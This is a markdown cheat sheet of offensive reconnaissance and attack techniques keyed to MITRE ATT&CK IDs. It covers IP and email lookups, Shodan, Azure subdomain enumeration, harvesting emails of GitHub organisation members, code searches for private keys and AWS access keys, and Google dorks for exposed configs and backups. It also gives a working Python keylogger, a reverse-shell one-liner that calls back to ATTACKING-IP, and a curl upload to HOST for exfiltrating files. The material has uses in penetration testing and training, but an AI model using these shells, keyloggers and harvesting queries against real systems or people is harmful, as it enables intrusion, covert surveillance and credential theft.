# Threat Intelligence TTPs

## Table of Contents

- [Query IP geolocation information with IP2Location.io (T1016)](#query-ip-geolocation-information-with-ip2locationio-t1016)
- [Enumerating IPs with IPInfo (T1016)](#enumerating-ips-with-ipinfo-t1016)
- [Enumerating Domains with RDAP (T1589)](#enumerating-domains-with-rdap-t1589)
- [Email Recon (T1589.002)](#email-recon-t1589002)
- [nrich IP Enumeration (T1595.002)](#nrich-ip-enumeration-t1595002)
- [Extracting PDF Text with Python Image OCR (T1213)](#extracting-pdf-text-with-python-image-ocr-t1213)
- [Threat Intelligence Streams with Python and Reddit (T1589)](#threat-intelligence-streams-with-python-and-reddit-t1589)
- [Python HTTPS Server (T1105)](#python-https-server-t1105)
- [Enumerating Anonymous FTP Logins Using Python (T1046)](#enumerating-anonymous-ftp-logins-using-python-t1046)
- [Python Keylogger (T1056.001)](#python-keylogger-t1056001)
- [Python Reverse Shell (T1059.006)](#python-reverse-shell-t1059006)
- [Python Basic File Upload (T1105)](#python-basic-file-upload-t1105)
- [Generating HoneyDocs with Python (T1203)](#generating-honeydocs-with-python-t1203)
- [Shodan CLI (T1595)](#shodan-cli-t1595)
- [Azure Subdomain Enumeration (T1595.003)](#azure-subdomain-enumeration-t1595003)
- [GitHub Email Addresses (T1589.002)](#github-email-addresses-t1589002)
- [Code Enumeration with Grep App (T1213)](#code-enumeration-with-grep-app-t1213)
- [Certificate Transparency Logs Enumeration with Go (T1596.002)](#certificate-transparency-logs-enumeration-with-go-t1596002)

---

## Query IP geolocation information with IP2Location.io (T1016)
> [!IMPORTANT]
> For a comprehensive list of threat intelligence search engines, see this [awesome list](https://github.com/edoardottt/awesome-hacker-search-engines)

## Query IP geolocation information with IP2Location.io

``` bash
curl -s "https://api.ip2location.io/?ip=8.8.8.8&format=json" | jq
```

```json
{
    "ip": "8.8.8.8",
    "country_code": "US",
    "country_name": "United States of America",
    "region_name": "California",
    "city_name": "Mountain View",
    "latitude": 37.38605,
    "longitude": -122.08385,
    "zip_code": "94035",
    "time_zone": "-07:00",
    "asn": "15169",
    "as": "Google LLC",
    "is_proxy": false,
    "message": "Limit to 500 queries per day. Sign up for a Free plan at https://www.ip2location.io to get 30K queries per month."
}
```

## Enumerating IPs with IPInfo (T1016)

```curl ipinfo.io/54.90.107.240```

```json
{
  "ip": "54.90.107.240",
  "hostname": "ec2-54-90-107-240.compute-1.amazonaws.com",
  "city": "Virginia Beach",
  "region": "Virginia",
  "country": "US",
  "loc": "36.8512,-76.1692",
  "org": "AS14618 Amazon.com, Inc.",
  "postal": "23465",
  "readme": "https://ipinfo.io/missingauth"
}
```

You can also utilize <https://cybergordon.com/> to check for IP reputation!

## Enumerating Domains with RDAP (T1589)

The Registration Data Access Protocol (RDAP) is the definitive source for delivering generic top-level domain name (gTLD) registration information in place of sunsetted WHOIS services. The `rdap` command is a full-featured, command-line interface (CLI) client for RDAP. It supports RDAP bootstrapping, caching, different output formats, and many more features.

![rdap](https://github.com/user-attachments/assets/e744a79f-75b0-4e40-a3b1-29fe1cd94455)

### Basic Queries

```sh
# Domain
rdap example.com

# TLD
rdap .com

# IP Address
rdap 192.0.2.1

# CIDR
rdap 10/8

# ASN
rdap as64496

# URL
rdap https://rdap.iana.org/domain/com
```

## Email Recon (T1589.002)

```curl emailrep.io/john.smith@gmail.com```

```json
{
  "email": "john.smith@gmail.com",
  "reputation": "high",
  "suspicious": false,
  "references": 91,
  "details": {
    "blacklisted": false,
    "malicious_activity": false,
    "malicious_activity_recent": false,
    "credentials_leaked": true,
    "credentials_leaked_recent": false,
    "data_breach": true,
    "last_seen": "07/27/2019",
    "domain_exists": true,
    "domain_reputation": "n/a",
    "new_domain": false,
    "days_since_domain_creation": 8773,
    "suspicious_tld": false,
    "spam": false,
    "free_provider": true,
    "disposable": false,
    "deliverable": true,
    "accept_all": false,
    "valid_mx": true,
    "spoofable": true,
    "spf_strict": true,
    "dmarc_enforced": false,
    "profiles": [
      "lastfm",
      "pinterest",
      "foursquare",
      "aboutme",
      "spotify",
      "twitter",
      "vimeo"
    ]
  }
}
```

### Hunter.io

- Search for email addresses associated with a specific domain or company. You can also search for specific individuals by providing their name and the company domain:

```sh
curl -X GET "https://api.hunter.io/v2/email-finder?domain=reddit.com&first_name=Alexis&last_name=Ohanian&api_key=XXXXXXXXXXXXXXX"
```

For manual email research, [UserSearch](https://usersearch.com/) combines email, username and phone lookups with premium data sources in one platform. Some username searches need no account; full access requires an account and premium data is paid. Use identifiers within the assessment scope and corroborate matches against the original sources.

## nrich IP Enumeration (T1595.002)

A command-line tool to quickly analyze all IPs in a file and see which ones have open ports/ vulnerabilities. Can also be fed data from stdin to be used in a data pipeline.

### Install

```bash
wget https://gitlab.com/api/v4/projects/33695681/packages/generic/nrich/latest/nrich_latest_amd64.deb
sudo dpkg -i nrich_latest_amd64.deb
```

### Confirmation

```sh
$ echo 149.202.182.140 | nrich -
149.202.182.140 (ftptech1.pcsoft.fr)
  Ports: 21, 80, 111, 443
  CPEs: cpe:/a:proftpd:proftpd:1.3.5b, cpe:/a:apache:http_server:2.4.25
  Vulnerabilities: CVE-2018-11763, CVE-2019-0220, CVE-2017-15710, CVE-2018-1312, CVE-2019-0197, CVE-2017-9798, CVE-2018-1283, CVE-2017-7668, CVE-2017-3169, CVE-2017-15715, CVE-2017-7659, CVE-2018-1333, CVE-2019-0211, CVE-2019-12815, CVE-2017-3167, CVE-2017-9788, CVE-2019-0196, CVE-2017-7679, CVE-2018-17199
```

### Usage

```sh
$ nrich --help
nrich 0.1.0
Add network information to IPs

USAGE:
    nrich [OPTIONS] <filename>

FLAGS:
    -h, --help       Prints help information
    -V, --version    Prints version information

OPTIONS:
    -o, --output <output>    Output format (shell or json) [default: shell]

ARGS:
    <filename>    File containing an IP per line. Non-IPs are ignored
```

## Extracting PDF Text with Python Image OCR (T1213)

```python
#!/usr/bin/env python3

from PIL import Image
import pyTesseract
import numpy as np

# Simple PDF Image OCR Extractor

file = '/home/rosesecurity/Desktop/Target_OrgChart.pdf'
pdf_img = np.array(Image.open(file))
text = pyTesseract.image_to_string(pdf_img)
```

## Threat Intelligence Streams with Python and Reddit (T1589)

Enumerate new Reddit comments for threat intelligence. This script can be modified with regular expressions to hone in on exploit development, modern threats, and any newsworthy cyber events.

```python
#!/usr/bin/env python3

import praw

reddit = praw.Reddit(client_id ='xxxxxxxxxxxxxxx',
                     client_secret ='xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
                     user_agent ='Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36',
                     username ='username',
                     password ='pass')


for comment in reddit.subreddit('hacking+infosec+redteamsec+cybersecurity+netsec+hackernews+malware+blueteamsec').stream.comments():
    print(comment.body)
```

## Python HTTPS Server (T1105)

```python
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
```

Source: ```https://book.hacktricks.xyz/generic-methodologies-and-resources/exfiltration```

## Enumerating Anonymous FTP Logins Using Python (T1046)

```python
#!/usr/bin/python3

from ftplib import FTP
import sys

ips = open(sys.argv[1], 'r')
r = ips.readlines()
for item in r:
    item = item.strip()
    print("[+] Connecting to: %s \n" %item)
    try:
        ftp = FTP(item, timeout=3)
        ftp.login()

        if ftp.retrlines('LIST') != 0:
            print("[+] Anonymous login enabled on Host: %s \n" %item)
            print("="*70+"\n")
    except:
        print("[+] Unable to Connect to Host: %s\n" %item)
        print("="*70+"\n")
```

1. Usage : ```python3 FTPLoginChecker.py ip_addresses.txt```
2. Note : Use shodan_eye.py to search for FTP servers that have the ```anon``` login enabled.
3. Search Keyword : ```230 anonymous```

## Python Keylogger (T1056.001)

```python
import pyHook, pythoncom, logging
logging.basicConfig(filename='mykeylogger.txt', level=logging.DEBUG, format='%(message)s')

def OnKeyboardEvent(event):
    logging.log(logging.DEBUG,chr(event.Ascii))
    return True

hooks_manager = pyHook.HookManager()
hooks_manager.KeyDown = OnKeyboardEvent
hooks_manager.HookKeyboard()
pythoncom.PumpMessages()
```

Mailtrap.io implementation:

```python
from pynput import keyboard
from pynput.keyboard import Listener
...
keyboard_listener = keyboard.Listener(on_press=self.save_data)
with keyboard_listener:
    self.report()
    keyboard_listener.join()
```

## Python Reverse Shell (T1059.006)

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKING-IP",80));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

## Python Basic File Upload (T1105)

```python
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

## Generating HoneyDocs with Python (T1203)

Python's Faker module can be utilized to create honeydocs of PII with malicious macros, wordlists, emails for login brute-forcing, and much more.

```python
import pandas as pd
from faker import Faker

# Create a Faker object
fake = Faker()

# Options to data:
fake.name()
fake.text()
fake.address()
fake.email()
fake.date()
fake.country()
fake.phone_number()
fake.random_number(digits=5)

# Example DataFrame
faker_df = pd.DataFrame({'date':[fake.date() for i in range(10)],
                         'name':[fake.name() for i in range(10)],
                         'email':[fake.email() for i in range(10)],
                         'text':[fake.text() for i in range(10)]})
faker_df
```

## Shodan CLI (T1595)

The `shodan` command-line interface (CLI) is packaged with the official Python library for Shodan, which means if you're running the latest version of the library you already have access to the CLI. To install the new tool simply execute:

```sh
easy_install shodan
```

Once the tool is installed you have to initialize the environment with your [API key](https://account.shodan.io/) using `shodan init`:

```sh
shodan init YOUR_API_KEY
```

### `count`

Returns the number of results for a search query:

```sh
shodan count microsoft iis 6.0
5310594
```

### `host`

See information about the host such as where it's located, what ports are open and which organization owns the IP:

```sh
shodan host 189.201.128.250
```

### `myip`

Returns your Internet-facing IP address:

```sh
shodan myip
199.30.49.210
```

### `search`

This command lets you search Shodan and view the results in a terminal-friendly way. By default it will display the IP, port, hostnames and data. You can use the `--fields` parameter to print whichever banner fields you're interested in:

```sh
shodan search --fields ip_str,port,org,hostnames microsoft iis 6.0
```

## Azure Subdomain Enumeration (T1595.003)

A simple Go program for enumerating Azure targets:

```go
package main

import (
 "flag"
 "fmt"
 "net"
 "os"

 "github.com/miekg/dns"
)

type Config struct {
 Domain       string
 Permutations bool
 EnumA        bool
 EnumCNAME    bool
 EnumMX       bool
 EnumNS       bool
 EnumSOA      bool
 EnumTXT      bool
}

func main() {
 cfg := parseFlags()
 if cfg.Domain == "" {
  flag.Usage()
  os.Exit(1)
 }

 subdomains := []string{
  ".onmicrosoft.com", ".scm.azurewebsites.net", ".azurewebsites.net", ".p.azurewebsites.net", ".cloudapp.net",
  ".file.core.windows.net", ".blob.core.windows.net", ".queue.core.windows.net", ".table.core.windows.net",
  ".mail.protection.outlook.com", ".sharepoint.com", ".redis.cache.windows.net", ".documents.azure.com",
  ".database.windows.net", ".vault.azure.net", ".azureedge.net", ".search.windows.net", ".azure-api.net", ".azurecr.io",
 }

 targets := generateTargetDomains(cfg, subdomains)
 for _, t := range targets {
  if cfg.EnumA && hasARecord(t) {
   fmt.Printf("[+] Discovered: %s\n", t)
   performLookups(cfg, t)
  }
 }
}

func parseFlags() Config {
 var c Config
 flag.StringVar(&c.Domain, "domain", "", "Target domain without TLD (e.g., victim)")
 flag.BoolVar(&c.Permutations, "perm", false, "Generate keyword permutations around the domain")
 flag.BoolVar(&c.EnumA, "a", true, "Enumerate A records")
 flag.BoolVar(&c.EnumCNAME, "cname", true, "Enumerate CNAME records")
 flag.BoolVar(&c.EnumMX, "mx", true, "Enumerate MX records")
 flag.BoolVar(&c.EnumNS, "ns", true, "Enumerate NS records")
 flag.BoolVar(&c.EnumSOA, "soa", true, "Enumerate SOA records")
 flag.BoolVar(&c.EnumTXT, "txt", true, "Enumerate TXT records")
 flag.Parse()
 return c
}

func generateTargetDomains(cfg Config, subs []string) []string {
 bases := []string{cfg.Domain}
 if cfg.Permutations {
  keywords := []string{
   "root", "web", "api", "azure", "azure-logs", "data", "database", "data-private", "data-public", "dev",
   "development", "demo", "files", "filestorage", "internal", "keys", "logs", "private", "prod", "production",
   "public", "service", "services", "splunk", "sql", "staging", "storage", "storageaccount", "test", "useast",
   "useast2", "centralus", "northcentralus", "westcentralus", "westus", "westus2",
  }
  for _, k := range keywords {
   bases = append(bases, fmt.Sprintf("%s-%s", cfg.Domain, k))
   bases = append(bases, fmt.Sprintf("%s-%s", k, cfg.Domain))
  }
 }

 var targets []string
 for _, b := range bases {
  for _, s := range subs {
   targets = append(targets, b+s)
  }
 }
 return targets
}

func hasARecord(d string) bool {
 _, err := net.LookupIP(d)
 return err == nil
}

func performLookups(cfg Config, d string) {
 if cfg.EnumA {
  if ips, _ := net.LookupIP(d); len(ips) > 0 {
   fmt.Printf("  A     %v\n", ips)
  }
 }
 if cfg.EnumCNAME {
  if c, err := net.LookupCNAME(d); err == nil {
   fmt.Printf("  CNAME %s\n", c)
  }
 }
 if cfg.EnumNS {
  if nss, err := net.LookupNS(d); err == nil {
   var hosts []string
   for _, ns := range nss {
    hosts = append(hosts, ns.Host)
   }
   fmt.Printf("  NS    %v\n", hosts)
  }
 }
 if cfg.EnumMX {
  if mxs, err := net.LookupMX(d); err == nil {
   var entries []string
   for _, mx := range mxs {
    entries = append(entries, fmt.Sprintf("%s (%d)", mx.Host, mx.Pref))
   }
   fmt.Printf("  MX    %v\n", entries)
  }
 }
 if cfg.EnumTXT {
  if txts, err := net.LookupTXT(d); err == nil {
   fmt.Printf("  TXT   %v\n", txts)
  }
 }
 if cfg.EnumSOA {
  if soa, err := querySOA(d); err == nil {
   fmt.Printf("  SOA   %s\n", soa)
  }
 }
}

func querySOA(name string) (string, error) {
 m := new(dns.Msg)
 m.SetQuestion(dns.Fqdn(name), dns.TypeSOA)

 in, err := dns.Exchange(m, "8.8.8.8:53")
 if err != nil {
  return "", err
 }
 for _, ans := range in.Answer {
  if soa, ok := ans.(*dns.SOA); ok {
   return soa.String(), nil
  }
 }
 return "", fmt.Errorf("SOA record not found")
}
```

Output:

```sh
azscan -domain umgc

[+] Discovered: umgc.mail.protection.outlook.com
  A     [2a01:111:f403:c927::1 2a01:111:f403:f90c:: 2a01:111:f403:f802::3 2a01:111:f403:c927:: 52.101.10.6 52.101.40.2 52.101.11.7 52.101.41.54]
  CNAME umgc.mail.protection.outlook.com.
[+] Discovered: umgc.vault.azure.net
  A     [20.125.170.76 20.125.170.77 20.125.170.78]
  CNAME data-prod-ncu.vaultcore.azure.net.
```

## GitHub Email Addresses (T1589.002)

- A script for enumerating GitHub to find a user's email:

```sh
#!/usr/bin/env bash

# A script for enumerating GitHub to find a user's email

USERNAME="$1"
if [ -z "$USERNAME" ]; then
  echo "Usage: $0 <github_username>"
  exit 1
fi

echo "Searching emails for GitHub user: $USERNAME"

echo -e "\nChecking public profile..."
PROFILE_EMAIL=$(curl -s "https://api.github.com/users/$USERNAME" | jq -r '.email')
if [ "$PROFILE_EMAIL" != "null" ] && [ -n "$PROFILE_EMAIL" ]; then
  echo "Public profile email: $PROFILE_EMAIL"
else
  echo "No public email found on profile."
fi

echo -e "\nChecking recent commit activity..."
EMAILS=$(curl -s "https://api.github.com/users/$USERNAME/events/public" |
  jq -r '.[].payload.commits[]? | select(.author.email | contains("noreply") | not) | .author.email' |
  sort -u)

if [ -n "$EMAILS" ]; then
  echo "Emails found in recent commits:"
  echo "$EMAILS"
else
  echo "No commit emails found."
fi
```

- Script to enumerate all users in a GitHub organization and find their public emails

```sh
#!/usr/bin/env bash

# Script to enumerate all users in a GitHub org and find their public emails using gh CLI

ORG="$1"
PER_PAGE=100

if [ -z "$ORG" ]; then
  echo "Usage: $0 <github_organization>"
  exit 1
fi

echo "Enumerating users and searching for public emails in GitHub organization: $ORG"

page=1
while :; do
  USERS=$(gh api "/orgs/$ORG/members?per_page=$PER_PAGE&page=$page" | jq -r '.[].login')
  [ -z "$USERS" ] && break

  for USERNAME in $USERS; do
    PROFILE_EMAIL=$(gh api "/users/$USERNAME" | jq -r '.email // empty')
    if [ -n "$PROFILE_EMAIL" ]; then
      echo "$USERNAME: $PROFILE_EMAIL"
    else
      echo "$USERNAME: No public email"
    fi
  done

  ((page++))
done
```

## Code Enumeration with Grep App (T1213)

- Rapidly scan millions of code repositories with Grep App:

```sh
curl -s -H "Accept: application/json" "https://grep.app/api/search?q=-----BEGIN+RSA+PRIVATE+KEY-----" | jq '.'
```

```sh
curl -sG "https://grep.app/search" \
  --data-urlencode "regexp=true" \
  --data-urlencode 'q="AKIA[A-Z0-9]{16}|ASIA[A-Z0-9]{16}"' \
  | sed -n 's/.*<mark>\([^<]*\)<\/mark>.*/\1/p' \
  | sort -u
```

## Certificate Transparency Logs Enumeration with Go (T1596.002)

Certificate Transparency (CT) logs are publicly accessible repositories that record all SSL/TLS certificates issued by Certificate Authorities. These logs make it possible to monitor certificate issuance, detect misissued certificates, and discover subdomains and services associated with a target domain.

A popular way to search these logs is via [crt.sh](https://crt.sh), which provides a web interface and API for querying certificate records. For programmatic access in Go applications, the [go-crtsh](https://github.com/The-Infra-Company/go-crtsh) library offers a convenient wrapper around the crt.sh API:

```go
package main

import (
    "context"
    "fmt"
    "log"

    gocrtsh "github.com/The-Infra-Company/go-crtsh"
)

func main() {
    client := gocrtsh.New()
    ctx := context.Background()

    records, err := client.BasicSearch(ctx, "target.com")
    if err != nil {
        log.Fatal(err)
    }

    fmt.Printf("Found %d certificates for target.com\n", len(records))
}
```

## Google Dorks

### General Exposure

- `allinurl:XFrame.html` - Microsoft Lync Server AutoDiscover
- `"index of" "*.usernames.txt"` - Sensitive username files
- `intext:"index of" "upi" "wp-content"` - Uploads / transaction details
- `inurl:"/index.php?route=account/password"` - Account password pages
- `intitle:"index of" "wp-config.php.bak"` - WordPress config backups
- `inurl:"/.git"` - Exposed `.git` folders

### Backups And Documents

- `ext:bkf | ext:bkp | ext:bak | ext:old | ext:backup` - Backup files
- `ext:doc | ext:docx | ext:odt | ext:pdf | ext:rtf | ext:sxw | ext:psw | ext:ppt | ext:pptx | ext:pps | ext:csv` - Document files
- `not for distribution | confidential | "employee only" | proprietary | top secret | classified | trade secret | internal | private filetype:xls OR filetype:csv OR filetype:doc OR filetype:pdf` - Confidential files

### Configs And Databases

- `ext:xml | ext:conf | ext:cnf | ext:reg | ext:inf | ext:rdp | ext:cfg | ext:txt | ext:ora | ext:env | ext:ini` - Config files
- `ext:sql | ext:dbf | ext:mdb` - Database files

### Errors And Debug Info

- `intext:"sql syntax near" | intext:"syntax error has occurred" | intext:"incorrect syntax near" | intext:"unexpected end of SQL command" | intext:"Warning: mysql_connect()" | intext:"Warning: mysql_query()" | intext:"Warning: pg_connect()"` - SQL errors
- `"PHP Parse error" | "PHP Warning" | "PHP Error"` - PHP errors
- `intitle:index.of | ext:log | ext:php intitle:phpinfo "published by the PHP Group" | inurl:shell | inurl:backdoor | inurl:wso | inurl:cmd | shadow | passwd | boot.ini | inurl:readme | inurl:license | inurl:install | inurl:setup | inurl:config | inurl:"/phpinfo.php" | inurl:".htaccess" | ext:swf` - Interesting files and debug pages

### Apps And Portals

- `inurl:wp-content | inurl:wp-includes` - WordPress files
- `inurl:signup | inurl:register | intitle:Signup` - Signup / registration pages
- `intitle:traefik inurl:8080/dashboard` - Traefik dashboards
- `intitle:"Dashboard [Jenkins]"` - Jenkins dashboards
- `ext:action | ext:struts | ext:do` - Apache Struts endpoints
- `inurl:redir | inurl:url | inurl:redirect | inurl:return | inurl:src=http | inurl:r=http` - Open redirect parameters

### Third-Party Recon

- `site:trello.com | site:*.atlassian.net "<domain_keyword>"` - Project management references
- `site:*.domain.com` - Subdomains
- `site:github.com | site:gitlab.com | site:bitbucket.org "<domain_keyword>"` - Git sites
- `site:.s3.amazonaws.com | site:storage.googleapis.com | site:amazonaws.com "<domain_keyword>"` - Cloud buckets
- `intitle:traefik inurl:8080/dashboard "<domain_keyword>"` - Traefik by keyword
- `intitle:"Dashboard [Jenkins]" "<domain_keyword>"` - Jenkins by keyword
- `site:sharecode.io | site:controlc.com | site:codepad.co | site:ideone.com | site:codebeautify.org | site:jsdelivr.com | site:codeshare.io | site:codepen.io | site:repl.it | site:jsfiddle.net "<domain_keyword>"` - Code sharing sites
- `site:gitter.im | site:papaly.com | site:productforums.google.com | site:coggle.it | site:replt.it | site:ycombinator.com | site:libraries.io | site:npm.runkit.com | site:npmjs.com | site:scribd.com "<domain_keyword>"` - Other third-party sites
- `site:stackoverflow.com "<domain>"` - Stack Overflow references
- `site:justpaste.it | site:heypasteit.com | site:pastebin.com "<domain_keyword>"` - Paste sites
- `site:linkedin.com employees "<domain>"` - LinkedIn employees
